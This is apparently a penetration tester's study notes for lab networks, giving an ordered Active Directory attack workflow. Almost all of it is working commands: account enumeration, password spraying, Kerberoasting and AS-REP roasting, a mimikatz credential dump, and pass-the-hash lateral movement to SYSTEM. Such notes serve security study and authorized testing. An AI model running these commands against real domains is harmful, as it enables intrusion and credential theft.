# 05 · Active Directory

Standalone boxes get me a shell; the domain is where the points are. This is the order I
worked AD across the multi-host lab networks — once I have one foothold, the whole domain
tends to fall from credential reuse and SYSTEM-level lateral movement.

> Placeholders: `$DC` = domain controller IP, `$TARGET` = a domain host, `$KALI` = my IP,
> `DOMAIN` = the domain, `user`/`'<pass>'`/`<hash>` = recovered creds.
>
> I don't use BloodHound on these — I map the domain with `net` and NetExec. If you want a
> graph, that's a separate tool to add.

## 1. Enumerate the domain from the foothold

Living off the land on the first Windows host, before anything else:

```powershell
net user /domain                       # every domain account — build the user list
net localgroup administrators          # local admins (spot backdoor/pre-set accounts)
net localgroup "Remote Management Users"
```

Mapping all valid domain accounts early beats hunting locally — the user list drives
everything that follows.

## 2. Check the password policy *before* spraying

NetExec's `--pass-pol` lives on the **smb** module. Always pull the lockout threshold first
so a spray doesn't lock accounts:

```bash
nxc smb $DC -u user -p '<pass>' --pass-pol
```

## 3. Spray recovered creds across the network

The domain usually falls to reuse. Spray a recovered password/hash across the internal
*and* external host lists, looking for local `Administrator` reuse:

```bash
nxc smb internal.txt -u Administrator -p '<pass>'            # password reuse sweep
nxc smb internal.txt -u Administrator -p '<pass>' --local-auth   # local SAM, not domain
nxc winrm $TARGET -u user -H <hash>                          # verify creds / PtH over WinRM
```

`--local-auth` matters: a local admin account (e.g. a DMZ admin) authenticates against the
local SAM, not AD — without the flag the check fails against the domain.

## 4. Kerberos (from Kali, with one domain credential)

```bash
# AS-REP roasting — accounts without pre-auth
impacket-GetNPUsers DOMAIN/user:'<pass>' -dc-ip $DC -request -format hashcat

# Kerberoasting — service accounts (SPNs)
impacket-GetUserSPNs DOMAIN/user:'<pass>' -dc-ip $DC -request

# crack the TGS offline
hashcat -m 13100 spn.hash /usr/share/wordlists/rockyou.txt
```

**Clock skew gotcha:** if `GetUserSPNs` throws `KRB_AP_ERR_SKEW (Clock skew too great)`,
sync Kali to the DC first:

```bash
sudo rdate -n $DC        # or: sudo ntpdate $DC
```

## 5. Dump credentials

On a host where I have admin/SYSTEM — my mimikatz one-liner:

```bat
mimikatz.exe "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" ^
  "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit" > mk.txt
```

Or pull hashes offline from the registry hives when I only have the files:

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

Every NTLM hash and plaintext goes in the loot list and gets sprayed again (step 3).

## 6. Lateral movement → SYSTEM

```bash
impacket-psexec DOMAIN/Administrator:'<pass>'@$TARGET        # interactive SYSTEM shell
impacket-wmiexec DOMAIN/user@$TARGET -hashes :<hash>         # pass-the-hash when WinRM is blocked
evil-winrm -i $TARGET -u user -p '<pass>'                    # or  -H <hash>  for PtH
xfreerdp /v:$TARGET /u:user /p:'<pass>' /drive:kali,/home/boaz   # GUI + file drop
```

`psexec`/`wmiexec` spawn as `NT AUTHORITY\SYSTEM`, so on those hosts there's **no local
privesc step** — straight to `proof.txt`. Repeat from each new host until the DC falls.

→ for getting tools in and routing deeper: [Pivoting & Transfers](06-pivoting-and-transfers.md)

*— boaz*
